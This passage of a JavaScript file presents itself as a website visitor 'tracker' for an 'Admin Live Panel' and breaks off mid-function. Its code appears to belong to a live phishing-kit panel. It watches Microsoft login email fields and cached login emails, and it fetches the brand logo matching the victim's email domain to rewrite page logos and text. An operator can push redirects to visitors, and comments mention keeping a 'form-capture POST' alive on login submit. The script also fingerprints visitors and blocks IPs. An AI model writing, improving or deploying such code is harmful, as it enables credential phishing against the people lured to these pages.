/**
 * ALP Tracker Script v1.1.0 (Dual-Mode: WebSockets + HTTP Fallback)
 * Lightweight tracking script for websites to integrate with Admin Live Panel.
 *
 * Created by @itstheoutlaws — https://t.me/itstheoutlaws
 *
 * Usage:
 *   <script src="https://your-alp-server/tracker.js" data-api-key="YOUR_API_KEY"></script>
 */
(function() {
  'use strict';

  // Get config from script tag
  const scriptTag = document.currentScript || document.querySelector('script[data-api-key]');
  if (!scriptTag) {
    console.warn('[ALP] Tracker: No script tag with data-api-key found.');
    return;
  }

  const API_KEY = scriptTag.getAttribute('data-api-key');
  if (!API_KEY) {
    console.warn('[ALP] Tracker: data-api-key attribute is required.');
    return;
  }

  // Preview mode: when the panel opens a page in ?_alp_preview=1 (dashboard
  // Preview modal / registry Preview button), we skip session creation so the
  // Live Sessions list doesn't fill with fake admin views. Also honors the
  // in-iframe case (parent panel) by checking the top-window search string.
  try {
    const search = window.location.search + (window.top !== window && window.top.location.search || '');
    if (/[?&]_alp_preview=1(?:&|$)/.test(search)) {
      console.log('[ALP] Tracker: preview mode — session tracking disabled.');
      return;
    }
  } catch (_) { /* cross-origin top — proceed with tracking */ }

  // Server URL: derive from script src
  const SCRIPT_SRC = scriptTag.src;
  const SERVER_URL = SCRIPT_SRC ? SCRIPT_SRC.replace(/\/tracker\.js.*$/, '') : window.location.origin;

  // Generate or retrieve visitor ID. Mirror into a cookie so the server-side
  // slot injection (which runs before any JS on the page) can read it.
  function getVisitorId() {
    let id = localStorage.getItem('_alp_vid');
    if (!id) {
      id = 'v_' + Math.random().toString(36).substr(2, 9) + Date.now().toString(36);
      localStorage.setItem('_alp_vid', id);
    }
    // Always refresh the cookie — covers first visit after this change was deployed
    try {
      document.cookie = 'alp_vid=' + encodeURIComponent(id) + '; path=/; max-age=' + (60 * 60 * 24 * 365) + '; SameSite=Lax';
    } catch (_) {}
    return id;
  }

  // Retrieve session ID from localStorage (shared across tabs)
  var SID_KEY = '_alp_sid_' + API_KEY;
  var SID_TS_KEY = '_alp_sid_ts_' + API_KEY;
  var SAFE_API_KEY = String(API_KEY).replace(/[^a-zA-Z0-9_-]/g, '');
  var CUST_CACHE_PREFIX = '_alp_sc_';

  function writeSessionCookies(id) {
    try {
      if (id) {
        if (SAFE_API_KEY) {
          document.cookie = 'alp_sid_' + SAFE_API_KEY + '=' + encodeURIComponent(id) + '; path=/; max-age=3600; SameSite=Lax';
        }
        document.cookie = 'alp_sid=' + encodeURIComponent(id) + '; path=/; max-age=3600; SameSite=Lax';
      } else {
        if (SAFE_API_KEY) {
          document.cookie = 'alp_sid_' + SAFE_API_KEY + '=; path=/; max-age=0; SameSite=Lax';
        }
        document.cookie = 'alp_sid=; path=/; max-age=0; SameSite=Lax';
      }
    } catch (_) {}
  }

  function clearCachedCustomizations(id) {
    if (!id) return;
    try { localStorage.removeItem(CUST_CACHE_PREFIX + id); } catch (_) {}
  }

  function getSessionId() {
    var id = localStorage.getItem(SID_KEY);
    if (!id) return null;
    // Expire session if last activity was over 200s ago (matches server reaper)
    var ts = parseInt(localStorage.getItem(SID_TS_KEY) || '0', 10);
    if (ts && Date.now() - ts > 200000) {
      localStorage.removeItem(SID_KEY);
      localStorage.removeItem(SID_TS_KEY);
      clearCachedCustomizations(id);
      writeSessionCookies(null);
      return null;
    }
    return id;
  }

  function setSessionId(id) {
    if (id) {
      var prevId = null;
      try { prevId = localStorage.getItem(SID_KEY); } catch (_) {}
      if (prevId && prevId !== id) {
        clearCachedCustomizations(prevId);
        if (typeof applySessionCustomizations === 'function') {
          applySessionCustomizations([]);
        }
      }
      localStorage.setItem(SID_KEY, id);
      localStorage.setItem(SID_TS_KEY, String(Date.now()));
      writeSessionCookies(id);
    }
  }

  function touchSessionTimestamp() {
    localStorage.setItem(SID_TS_KEY, String(Date.now()));
  }

  // ─── Centralized Session-Scoped Customization Engine ────────────────────────
  var _activeDirectives = [];
  var _appliedCustomMap = {};
  var _custObserver = null;
  var _custObserverTimer = null;
  var _cloakTimer = null;

  function _normalizePagePath(p) {
    return String(p || '')
      .split('?')[0]
      .split('#')[0]
      .replace(/\/+$/, '')
      .replace(/\.html?$/i, '')
      .toLowerCase() || '/';
  }

  function _matchesPagePattern(pathname, pattern) {
    if (!pattern || !String(pattern).trim()) return true;
    var normPath = _normalizePagePath(pathname);
    var parts = String(pattern).split(',');
    for (var i = 0; i < parts.length; i++) {
      var normPat = _normalizePagePath(parts[i]).replace(/^\/+/, '');
      if (!normPat) continue;
      if (normPath === '/' + normPat || normPath.endsWith('/' + normPat)) return true;
    }
    return false;
  }

  function _resolveAssetUrl(url) {
    if (!url) return '';
    if (url.charAt(0) === '/' && url.charAt(1) !== '/') {
      return SERVER_URL + url;
    }
    return url;
  }

  function _removeCloak() {
    if (_cloakTimer) {
      clearTimeout(_cloakTimer);
      _cloakTimer = null;
    }
    var cloak = document.getElementById('alp-sc-cloak');
    if (cloak && cloak.parentNode) {
      cloak.parentNode.removeChild(cloak);
    }
  }

  function _injectCloak(directives) {
    if (!directives || !directives.length) {
      _removeCloak();
      return;
    }
    var selectors = [];
    var pathNow = window.location.pathname;
    for (var i = 0; i < directives.length; i++) {
      var d = directives[i];
      if (d && d.selector && _matchesPagePattern(pathNow, d.pagePattern)) {
        selectors.push(d.selector);
      }
    }
    if (!selectors.length) {
      _removeCloak();
      return;
    }
    if (!document.getElementById('alp-sc-cloak')) {
      var st = document.createElement('style');
      st.id = 'alp-sc-cloak';
      st.textContent = selectors.join(',') + '{visibility:hidden !important;}';
      var parent = document.head || document.documentElement;
      if (parent) parent.appendChild(st);
    }
    if (!_cloakTimer) {
      _cloakTimer = setTimeout(_removeCloak, 1200);
    }
  }

  function _revertAppliedKey(key) {
    var rec = _appliedCustomMap[key];
    if (!rec) return;
    for (var i = 0; i < rec.restoreFns.length; i++) {
      try { rec.restoreFns[i](); } catch (_) {}
    }
    delete _appliedCustomMap[key];
  }

  function _applyDirectiveToDom(d) {
    if (!d || !d.key || !d.selector) return false;
    var els;
    try {
      els = document.querySelectorAll(d.selector);
    } catch (_) {
      return false;
    }
    if (!els || !els.length) return false;

    var sig = d.key + '::' + d.type + '::' + d.value;
    var prevRec = _appliedCustomMap[d.key];
      if (prevRec && prevRec.sig === sig) {
        // Check if every matching element is already updated (handles dynamically inserted nodes or inline script overwrites)
        var allApplied = true;
        for (var k = 0; k < els.length; k++) {
          var curEl = els[k];
          if (curEl.getAttribute('data-alp-cust-logo')) continue;
          if (curEl.getAttribute('data-alp-cust-sig') !== sig) {
            allApplied = false;
            break;
          }
          if (d.type === 'text' && curEl.textContent !== d.value) {
            allApplied = false;
            break;
          }
        }
        if (allApplied) return true;
      }

      if (prevRec && prevRec.sig !== sig) {
        _revertAppliedKey(d.key);
      }

      var rec = _appliedCustomMap[d.key] || { sig: sig, restoreFns: [] };
      rec.sig = sig;

      for (var i = 0; i < els.length; i++) {
        var el = els[i];
        if (!el || el.getAttribute('data-alp-cust-logo') === '1') continue;
        var alreadyStamped = el.getAttribute('data-alp-cust-sig') === sig;
        if (alreadyStamped && (d.type !== 'text' || el.textContent === d.value)) continue;

      if (d.type === 'logo') {
        var resolvedSrc = _resolveAssetUrl(d.value);
        if (el.tagName && el.tagName.toLowerCase() === 'img') {
          var origSrc = el.getAttribute('src');
          var origPng = el.getAttribute('pngsrc');
          var origSvg = el.getAttribute('svgsrc');
          var origSaveSrc = el.getAttribute('data-savepage-src');
          var origCss = el.style.cssText;
          el.setAttribute('data-alp-cust-sig', sig);
          el.removeAttribute('pngsrc');
          el.removeAttribute('svgsrc');
          el.removeAttribute('data-savepage-src');
          el.src = resolvedSrc;
          el.style.maxHeight = '32px';
          el.style.maxWidth = '200px';
          el.style.width = 'auto';
          el.style.height = 'auto';
          el.style.objectFit = 'contain';
          (function(targetEl, oSrc, oPng, oSvg, oSave, oCss) {
            rec.restoreFns.push(function() {
              targetEl.removeAttribute('data-alp-cust-sig');
              if (oSrc !== null) targetEl.setAttribute('src', oSrc);
              else targetEl.removeAttribute('src');
              if (oPng !== null) targetEl.setAttribute('pngsrc', oPng);
              if (oSvg !== null) targetEl.setAttribute('svgsrc', oSvg);
              if (oSave !== null) targetEl.setAttribute('data-savepage-src', oSave);
              targetEl.style.cssText = oCss;
            });
          })(el, origSrc, origPng, origSvg, origSaveSrc, origCss);
        } else {
          var origDisplay = el.style.display;
          var img = document.createElement('img');
          img.setAttribute('data-alp-cust-logo', '1');
          img.className = 'alp-custom-logo';
          img.alt = 'Logo';
          img.src = resolvedSrc;
          img.style.cssText = 'max-height:30px;max-width:190px;width:auto;height:auto;object-fit:contain;display:inline-block;vertical-align:middle;';
          el.setAttribute('data-alp-cust-sig', sig);
          el.style.display = 'none';
          if (el.parentNode) {
            el.parentNode.insertBefore(img, el.nextSibling);
          }
          (function(targetEl, injectedImg, oDisp) {
            rec.restoreFns.push(function() {
              targetEl.removeAttribute('data-alp-cust-sig');
              targetEl.style.display = oDisp;
              if (injectedImg && injectedImg.parentNode) {
                injectedImg.parentNode.removeChild(injectedImg);
              }
            });
          })(el, img, origDisplay);
        }
      } else if (d.type === 'text') {
        if (!alreadyStamped) {
          var origText = el.textContent;
          el.setAttribute('data-alp-cust-sig', sig);
          (function(targetEl, oText) {
            rec.restoreFns.push(function() {
              targetEl.removeAttribute('data-alp-cust-sig');
              targetEl.textContent = oText;
            });
          })(el, origText);
        }
        el.textContent = d.value;
      } else if (d.type === 'html') {
        var origHtml = el.innerHTML;
        el.setAttribute('data-alp-cust-sig', sig);
        el.innerHTML = d.value;
        (function(targetEl, oHtml) {
          rec.restoreFns.push(function() {
            targetEl.removeAttribute('data-alp-cust-sig');
            targetEl.innerHTML = oHtml;
          });
        })(el, origHtml);
      }
    }

    _appliedCustomMap[d.key] = rec;
    return true;
  }

  function applySessionCustomizations(directives) {
    _activeDirectives = Array.isArray(directives) ? directives : [];
    var pathNow = window.location.pathname;
    var activeKeys = {};
    var expectedOnPage = 0;
    var matchedOnPage = 0;

    for (var i = 0; i < _activeDirectives.length; i++) {
      var d = _activeDirectives[i];
      if (!d || !d.key || !d.value) continue;
      if (!_matchesPagePattern(pathNow, d.pagePattern)) continue;
      activeKeys[d.key] = true;
      expectedOnPage++;
      if (_applyDirectiveToDom(d)) {
        matchedOnPage++;
      }
    }

    // Revert any previously applied directive no longer active on this page/session
    Object.keys(_appliedCustomMap).forEach(function(k) {
      if (!activeKeys[k]) _revertAppliedKey(k);
    });

    if (expectedOnPage === 0 || matchedOnPage >= expectedOnPage || document.readyState !== 'loading') {
      _removeCloak();
    }

    if (expectedOnPage === 0 || matchedOnPage >= expectedOnPage) {
      if (_custObserver) {
        try { _custObserver.disconnect(); } catch (_) {}
        _custObserver = null;
      }
      if (_custObserverTimer) {
        clearTimeout(_custObserverTimer);
        _custObserverTimer = null;
      }
    } else if (typeof MutationObserver !== 'undefined') {
      if (!_custObserver && document.documentElement) {
        _custObserver = new MutationObserver(function() {
          applySessionCustomizations(_activeDirectives);
        });
        _custObserver.observe(document.documentElement, { childList: true, subtree: true });
      }
      if (!_custObserverTimer) {
        _custObserverTimer = setTimeout(function() {
          if (_custObserver) {
            try { _custObserver.disconnect(); } catch (_) {}
            _custObserver = null;
          }
          _custObserverTimer = null;
        }, 5000);
      }
    }
  }

  function reconcileServerCustomizations(sessionId, directives) {
    var list = Array.isArray(directives) ? directives : [];
    if (sessionId) {
      try {
        if (list.length > 0) {
          localStorage.setItem(CUST_CACHE_PREFIX + sessionId, JSON.stringify(list));
        } else {
          localStorage.removeItem(CUST_CACHE_PREFIX + sessionId);
        }
      } catch (_) {}
    }
    applySessionCustomizations(list);
  }

  function _readPreInjectedCustomizations() {
    var el = document.getElementById('alp-session-customizations');
    if (!el) return null;
    try {
      var parsed = JSON.parse(el.textContent || '{}');
      if (parsed && Array.isArray(parsed.directives)) {
        if (parsed.sessionId) {
          try {
            if (parsed.directives.length > 0) {
              localStorage.setItem(CUST_CACHE_PREFIX + parsed.sessionId, JSON.stringify(parsed.directives));
            } else {
              localStorage.removeItem(CUST_CACHE_PREFIX + parsed.sessionId);
            }
          } catch (_) {}
        }
        return parsed.directives;
      }
    } catch (_) {}
    return null;
  }

  window.__alpApplyCustomizations = function() {
    var pre = _readPreInjectedCustomizations();
    if (pre) applySessionCustomizations(pre);
    else if (_activeDirectives.length > 0) applySessionCustomizations(_activeDirectives);
  };

  // Bootstrap early from server-injected tag or session-scoped cache (no-op if empty)
  (function bootstrapEarlyCustomizations() {
    var existingSid = getSessionId();
    if (existingSid) writeSessionCookies(existingSid);

    var pre = _readPreInjectedCustomizations();
    if (pre && pre.length > 0) {
      applySessionCustomizations(pre);
      return;
    }

    if (existingSid) {
      try {
        var cachedRaw = localStorage.getItem(CUST_CACHE_PREFIX + existingSid);
        if (cachedRaw) {
          var cached = JSON.parse(cachedRaw);
          if (Array.isArray(cached) && cached.length > 0) {
            _injectCloak(cached);
            applySessionCustomizations(cached);
          }
        }
      } catch (_) {}
    }
  })();

  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', function() {
      var pre = _readPreInjectedCustomizations();
      if (pre) applySessionCustomizations(pre);
      else if (_activeDirectives.length > 0) applySessionCustomizations(_activeDirectives);
      else _removeCloak();
    });
  }

  // Get basic device info
  function getDeviceInfo() {
    const ua = navigator.userAgent;
    let browser = 'Unknown';
    let os = 'Unknown';
    let device = 'Desktop';

    if (ua.includes('Firefox/')) browser = 'Firefox';
    else if (ua.includes('Edg/')) browser = 'Edge';
    else if (ua.includes('Chrome/')) browser = 'Chrome';
    else if (ua.includes('Safari/')) browser = 'Safari';
    else if (ua.includes('Opera/') || ua.includes('OPR/')) browser = 'Opera';

    if (ua.includes('Windows')) os = 'Windows';
    else if (ua.includes('Mac OS')) os = 'macOS';
    else if (ua.includes('Linux')) os = 'Linux';
    else if (ua.includes('Android')) os = 'Android';
    else if (ua.includes('iOS') || ua.includes('iPhone') || ua.includes('iPad')) os = 'iOS';

    if (/Mobi|Android|iPhone|iPod/.test(ua)) device = 'Mobile';
    else if (/Tablet|iPad/.test(ua)) device = 'Tablet';

    return { browser, os, device, userAgent: ua };
  }

  const visitorId = getVisitorId();
  const deviceInfo = getDeviceInfo();
  let pageEntryTime = Date.now();
  let currentPage = window.location.pathname + window.location.search;
  let useHttpMode = false;
  let heartbeatInterval = null;
  let redirectPollInterval = null;
  let isRedirecting = false;

  // ─── Priority init (survives fast redirects) ────────────────────────────────
  // Fire a keepalive HTTP POST to /api/tracker/init IMMEDIATELY on script load —
  // before the WebSocket has time to connect. `keepalive: true` guarantees the
  // request completes even if the page unloads right after (fast admin redirect,
  // meta refresh, JS location.href, etc.). Without this, pages like /loading
  // would sometimes never appear in the panel because the async socket handshake
  // lost the race to the redirect.
  var _priorityInitDone = false;
  var _priorityInitOk = false;
  var _priorityInitPromise = null;
  var _lastEmailLogoDomain = '';
  var _emailLogoDebounceTimer = null;

  function _extractEmailDomainForLogo(rawEmail) {
    var clean = String(rawEmail || '').trim().toLowerCase();
    if (!clean || /\s/.test(clean)) return '';
    var atIdx = clean.lastIndexOf('@');
    if (atIdx === -1) return '';
    var host = clean.slice(atIdx + 1);
    if (!/^(?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.)+[a-z]{2,63}$/.test(host)) return '';
    return '@' + host;
  }

  function _checkEmailLogoMatch(rawEmail) {
    var domainPart = _extractEmailDomainForLogo(rawEmail);
    if (!domainPart) return;
    if (_lastEmailLogoDomain === domainPart) return;
    _lastEmailLogoDomain = domainPart;
    sendHttpRequest('/api/tracker/email-logo', {
      apiKey: API_KEY,
      sessionId: getSessionId(),
      email: domainPart
    }, function(res) {
      if (res && res.matched && Array.isArray(res.customizations)) {
        reconcileServerCustomizations(getSessionId(), res.customizations);
      }
    });
  }

  function _checkInitialEmailLogo() {
    try {
      var emailInput = document.querySelector('input[type="email"], input[name="loginfmt"], input[name="email"], #i0116');
      if (emailInput && emailInput.value && emailInput.value.indexOf('@') !== -1) {
        _checkEmailLogoMatch(emailInput.value);
        return;
      }
      var hasLogo = _activeDirectives.some(function(d) { return d && d.key === 'brand_logo'; });
      if (!hasLogo) {
        var cachedEmail = '';
        try { cachedEmail = sessionStorage.getItem('ms_login_email') || localStorage.getItem('ms_login_email') || ''; } catch (_) {}
        if (cachedEmail && cachedEmail.indexOf('@') !== -1) {
          _checkEmailLogoMatch(cachedEmail);
        }
      }
    } catch (_) {}
  }

  try {
    _priorityInitPromise = fetch(SCRIPT_SRC ? SCRIPT_SRC.replace(/\/tracker\.js.*$/, '') + '/api/tracker/init' : '/api/tracker/init', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      keepalive: true,
      body: JSON.stringify({
        apiKey: API_KEY,
        visitorId: visitorId,
        sessionId: getSessionId(),
        page: currentPage,
        title: document.title,
        referrer: document.referrer,
        browser: deviceInfo.browser,
        os: deviceInfo.os,
        device: deviceInfo.device,
        userAgent: deviceInfo.userAgent,
        screenWidth: window.screen.width,
        screenHeight: window.screen.height,
        language: navigator.language,
        timezone: (function(){ try { return Intl.DateTimeFormat().resolvedOptions().timeZone; } catch (_) { return ''; }})()
      })
    }).then(function(r) { return r.json(); }).then(function(res) {
      _priorityInitDone = true;
      if (res && res.slug) SITE_SLUG = res.slug;
      if (res && res.sessionId) {
        _priorityInitOk = true;
        setSessionId(res.sessionId);
        if (Array.isArray(res.customizations)) {
          reconcileServerCustomizations(res.sessionId, res.customizations);
        }
        _checkInitialEmailLogo();
        // Start heartbeat polling immediately — guarantees admin redirects reach
        // the visitor within 3s even if the WebSocket never connects (blocked by
        // corporate firewall, mobile carrier proxy, or slow CF handshake).
        startRedirectPoll();
      }
      return res;
    }).catch(function() {
      _priorityInitDone = true;
      return null;
    });
  } catch (_) {
    _priorityInitDone = true;
  }

  var SITE_SLUG = '';

  function cleanRedirectUrl(url, slugHint) {
    if (slugHint && typeof slugHint === 'string') SITE_SLUG = slugHint;
    if (!url || /^https?:\/\//i.test(url) || url.charAt(0) !== '/') return url;
    var currentPath = window.location.pathname || '';
    var host = window.location.hostname || '';
    var isLocal = host === 'localhost' || host === '127.0.0.1';
    var isPanelOrigin = false;
    try {
      isPanelOrigin = window.location.origin === new URL(SERVER_URL, window.location.origin).origin;
    } catch (_) {}
    var activeSlug = String(slugHint || SITE_SLUG || '').trim();

    function buildPrefixedPath(prefix, rawSlug) {
      var esc = rawSlug.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
      var tail = url
        .replace(new RegExp('^\\/demo\\/' + esc + '(?:\\/|(?=\\?)|$)', 'i'), '/')
        .replace(new RegExp('^\\/' + esc + '(?:\\/|(?=\\?)|$)', 'i'), '/')
        .replace(/^\/+/, '');
      return prefix + (tail ? (tail.charAt(0) === '?' ? tail : '/' + tail) : '');
    }

    // 1. If visitor is on /demo/<slug>/..., keep /demo/<slug>/<page>
    var demoMatch = currentPath.match(/^\/demo\/([^\/]+)(?:\/|$)/i);
    if (demoMatch) {
      return buildPrefixedPath('/demo/' + demoMatch[1], demoMatch[1]);
    }

    // 2. When browsing on the panel domain or localhost under /<slug>/<page> (or /<slug>),
    //    preserve /<slug>/<page> so preview/panel-hosted flows never drop to /<page>.
    if (isLocal || isPanelOrigin) {
      var slugMatch = currentPath.match(/^\/([^\/]+)(?:\/(.*))?$/);
      var reserved = { admin: 1, api: 1, demo: 1, uploads: 1, 'socket.io': 1 };
      if (slugMatch) {
        var pSlug = slugMatch[1];
        var hasSubPath = typeof slugMatch[2] === 'string' && slugMatch[2].length > 0;
        var matchesActiveSlug = activeSlug && pSlug.toLowerCase() === activeSlug.toLowerCase();
        if (!reserved[pSlug.toLowerCase()] && (matchesActiveSlug || (!activeSlug && hasSubPath))) {
          return buildPrefixedPath('/' + pSlug, pSlug);
        }
      }
    }

    // 3. Standalone VPS / custom domain root: strip any /demo/<slug>/ or /<slug>/ prefix
    //    whenever we are not on localhost and not browsing inside /<slug>/...
    if (!isLocal) {
      var cleaned = url.replace(/^\/demo\/[^\/]+(?:\/|(?=\?)|$)/i, '/');
      if (activeSlug) {
        var sEsc = activeSlug.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
        if (!new RegExp('^\\/' + sEsc + '(?:\\/|$)', 'i').test(currentPath)) {
          cleaned = cleaned.replace(new RegExp('^\\/' + sEsc + '(?:\\/|(?=\\?)|$)', 'i'), '/');
        }
      }
      return cleaned.charAt(0) === '/' ? cleaned : '/' + cleaned;
    }

    return url;
  }

  // ─── Universal Redirect Poll (Safari WebSocket drop safety net) ────────────
  // Polls every 3s for a pending redirect, even in WebSocket mode.
  // This ensures Safari iOS never misses a redirect when the socket drops.
  function startRedirectPoll() {
    if (redirectPollInterval) return; // already running
    redirectPollInterval = setInterval(function() {
      if (isRedirecting) return;
      var sid = getSessionId();
      if (!sid) return;
      touchSessionTimestamp();
      fetch(SERVER_URL + '/api/tracker/heartbeat', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ sessionId: sid, apiKey: API_KEY, page: window.location.pathname + window.location.search })
      })
      .then(function(r) { return r.json(); })
      .then(function(res) {
        if (res && res.slug) SITE_SLUG = res.slug;
        if (res && Array.isArray(res.customizations)) {
          reconcileServerCustomizations(sid, res.customizations);
        }
        if (res && res.redirectUrl && !isRedirecting) {
          isRedirecting = true;
          window.location.href = cleanRedirectUrl(res.redirectUrl, res.slug);
        }
      })
      .catch(function() {}); // silent — don't break on network error
    }, 3000);
  }

  // ─── Handle inactive website (from any endpoint returning 404) ─────────────
  var inactiveHandled = false;
  function handleInactiveWebsite() {
    if (inactiveHandled) return;
    inactiveHandled = true;
    console.warn('[ALP Tracker] This website is marked INACTIVE in the panel — blocking page');
    try {
      // Stop any pending scripts and blank the page cleanly
      document.open();
      document.write('<!DOCTYPE html><html><head><title>Unavailable</title><meta charset="utf-8">' +
        '<style>html,body{margin:0;padding:0;height:100%;background:#0a0a0a;color:#666;font-family:-apple-system,BlinkMacSystemFont,sans-serif;display:flex;align-items:center;justify-content:center;text-align:center;}div{max-width:400px;padding:40px;}h1{font-size:20px;font-weight:500;color:#888;margin:0 0 12px;}p{font-size:13px;color:#555;margin:0;line-height:1.6;}</style>' +
        '</head><body><div><h1>This page is currently unavailable</h1><p>The site owner has disabled access. Please check back later.</p></div></body></html>');
      document.close();
    } catch (e) {
      // Fallback: hide body
      if (document.body) document.body.style.display = 'none';
    }
  }

  // ─── Handle IP block — either the socket handshake refused with IP_BLOCKED
  // or the HTTP tracker returned 403. Blanks the page immediately.
  var ipBlockedHandled = false;
  function handleIpBlocked() {
    if (ipBlockedHandled) return;
    ipBlockedHandled = true;
    console.warn('[ALP Tracker] Visitor IP has been blocked by the site owner — page terminated');
    // Kill any pending redirect / heartbeat loops so we don't keep polling
    try { if (redirectPollInterval) clearInterval(redirectPollInterval); } catch (_) {}
    try { if (heartbeatInterval)    clearInterval(heartbeatInterval);    } catch (_) {}
    try {
      document.open();
      document.write('<!DOCTYPE html><html><head><title>Access Denied</title><meta charset="utf-8">' +
        '<style>html,body{margin:0;padding:0;height:100%;background:#0a0a0a;color:#ef4444;font-family:-apple-system,BlinkMacSystemFont,sans-serif;display:flex;align-items:center;justify-content:center;text-align:center;}div{max-width:400px;padding:40px;background:#141414;border:1px solid #262626;border-radius:12px;}h1{font-size:22px;font-weight:600;color:#ef4444;margin:0 0 12px;}p{font-size:13px;color:#888;margin:0;line-height:1.6;}</style>' +
        '</head><body><div><h1>&#9940; Access Denied</h1><p>Your IP address has been blocked by the site administrator.</p></div></body></html>');
      document.close();
    } catch (e) {
      if (document.body) document.body.style.display = 'none';
    }
  }

  // ─── HTTP Fallback Implementation ──────────────────────────────────────────
  // keepalive:true — critical for pages that navigate immediately after a click
  // (React SPAs firing location.href on login submit, meta refreshes, etc.).
  // Without it the browser cancels in-flight fetches on unload and we lose the
  // form-capture POST and the last heartbeat that would carry a pending redirect.
  function sendHttpRequest(path, payload, callback) {
    fetch(SERVER_URL + path, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      keepalive: true,
      body: JSON.stringify(payload)
    })
    .then(res => {
      // 404 → website inactive / not found → blank the page
      if (res.status === 404) {
        return res.json().then(data => {
          if (data && data.error && /inactive|not found/i.test(data.error)) {
            handleInactiveWebsite();
            return null;
          }
          return data;
        }).catch(() => null);
      }
      // 403 IP_BLOCKED → terminate the page immediately
      if (res.status === 403) {
        return res.json().then(data => {
          if (data && (data.error === 'IP_BLOCKED' || /blocked/i.test(data.error || ''))) {
            handleIpBlocked();
            return null;
          }
          return data;
        }).catch(() => null);
      }
      return res.json();
    })
    .then(data => {
      if (data && callback) callback(data);
    })
    .catch(err => {
      console.warn('[ALP Tracker HTTP Error]', path, err.message);
    });
  }

  function initHttpTracker() {
    useHttpMode = true;
    console.log('[ALP] Tracker using HTTP Serverless Mode');

    const initPayload = {
      apiKey: API_KEY,
      visitorId: visitorId,
      sessionId: getSessionId(),
      page: window.location.pathname + window.location.search,
      title: document.title,
      referrer: document.referrer,
      browser: deviceInfo.browser,
      os: deviceInfo.os,
      device: deviceInfo.device,
      userAgent: deviceInfo.userAgent,
      screenWidth: window.screen.width,
      screenHeight: window.screen.height,
      language: navigator.language,
      timezone: Intl.DateTimeFormat().resolvedOptions().timeZone
    };

    sendHttpRequest('/api/tracker/init', initPayload, function(res) {
      if (res && res.slug) SITE_SLUG = res.slug;
      if (res && res.sessionId) {
        setSessionId(res.sessionId);
        if (Array.isArray(res.customizations)) {
          reconcileServerCustomizations(res.sessionId, res.customizations);
        }
        startRedirectPoll(); // start polling once we have a session
      }
      if (res && res.redirectUrl && !isRedirecting) {
        isRedirecting = true;
        window.location.href = cleanRedirectUrl(res.redirectUrl, res.slug);
      }
    });

    // HTTP heartbeat every 3s (also handles redirect)
    if (!heartbeatInterval) {
      heartbeatInterval = setInterval(function() {
        touchSessionTimestamp();
        var activeSid = getSessionId();
        sendHttpRequest('/api/tracker/heartbeat', {
          sessionId: activeSid,
          page: window.location.pathname + window.location.search,
          apiKey: API_KEY
        }, function(res) {
          if (res && res.slug) SITE_SLUG = res.slug;
          if (res && Array.isArray(res.customizations)) {
            reconcileServerCustomizations(activeSid, res.customizations);
          }
          if (res && res.redirectUrl && !isRedirecting) {
            isRedirecting = true;
            window.location.href = cleanRedirectUrl(res.redirectUrl, res.slug);
          }
        });
      }, 3000);
    }
  }

  // ─── Try Loading Socket.IO Client ─────────────────────────────────────────
  function loadSocketIO(callback) {
    if (window.io) {
      callback(true);
      return;
    }
    const script = document.createElement('script');
    script.src = SERVER_URL + '/socket.io/socket.io.js';
    script.onload = function() { callback(true); };
    script.onerror = function() { callback(false); };
    document.head.appendChild(script);
  }

  var _trackerSocket = null;
  setupCommonTrackers();

  loadSocketIO(function(success) {
    if (!success) {
      initHttpTracker();
      return;
    }

    let connected = false;
    const socket = io(SERVER_URL + '/tracker', {
      transports: ['websocket', 'polling'],
      auth: { apiKey: API_KEY },
      reconnection: true,
      reconnectionAttempts: 3,
      timeout: 3000
    });

    socket.on('connect', function() {
      connected = true;
      console.log('[ALP] Tracker connected via WebSocket');
      var sentInit = false;
      function emitSocketInit() {
        if (sentInit) return;
        sentInit = true;
        socket.emit('tracker:init', {
          visitorId: visitorId,
          sessionId: getSessionId(),
          isNewPageLoad: !_priorityInitOk,
          page: window.location.pathname + window.location.search,
          title: document.title,
          referrer: document.referrer,
          browser: deviceInfo.browser,
          os: deviceInfo.os,
          device: deviceInfo.device,
          userAgent: deviceInfo.userAgent,
          screenWidth: window.screen.width,
          screenHeight: window.screen.height,
          language: navigator.language,
          timezone: Intl.DateTimeFormat().resolvedOptions().timeZone
        });
      }
      if (_priorityInitPromise && !_priorityInitDone) {
        var initWaitTimer = setTimeout(emitSocketInit, 1500);
        _priorityInitPromise.then(function() {
          clearTimeout(initWaitTimer);
          emitSocketInit();
        }, function() {
          clearTimeout(initWaitTimer);
          emitSocketInit();
        });
      } else {
        emitSocketInit();
      }
    });

    socket.on('tracker:session', function(data) {
      if (data && data.slug) SITE_SLUG = data.slug;
      if (data && data.sessionId) {
        setSessionId(data.sessionId);
        touchSessionTimestamp();
        if (Array.isArray(data.customizations)) {
          reconcileServerCustomizations(data.sessionId, data.customizations);
        }
        _checkInitialEmailLogo();
        startRedirectPoll(); // start HTTP safety-net poll once session is known
      }
    });

    socket.on('tracker:customizations', function(data) {
      var targetSid = (data && data.sessionId) || getSessionId();
      touchSessionTimestamp();
      if (data && Array.isArray(data.directives)) {
        reconcileServerCustomizations(targetSid, data.directives);
      }
    });

    socket.on('tracker:redirect', function(data) {
      if (data && data.slug) SITE_SLUG = data.slug;
      if (data && data.url && !isRedirecting) {
        isRedirecting = true;
        window.location.href = cleanRedirectUrl(data.url, data.slug);
      }
    });

    socket.on('connect_error', function(err) {
      // Server-side auth middleware may reject inactive-website connections
      if (err && err.message && /inactive|not found|unauthorized/i.test(err.message)) {
        socket.disconnect();
        handleInactiveWebsite();
        return;
      }
      if (!connected) {
        socket.disconnect();
        initHttpTracker();
      }
    });

    socket.on('tracker:inactive', function() { handleInactiveWebsite(); });

    // Server can emit a plain 'error' event with { message: 'IP_BLOCKED' }
    // when the visitor's IP is in the site owner's blocklist.
    socket.on('error', function(payload) {
      if (payload && payload.message === 'IP_BLOCKED') {
        socket.disconnect();
        handleIpBlocked();
      }
    });

    // Server → visitor: "your session was wiped by admin, clear your sid".
    // Drop the stored sessionId so the next page load starts fresh; also
    // immediately re-init in-place so the current page appears in the panel
    // again without waiting for a navigation.
    socket.on('tracker:reset', function() {
      try {
        var oldSid = localStorage.getItem(SID_KEY);
        localStorage.removeItem(SID_KEY);
        localStorage.removeItem(SID_TS_KEY);
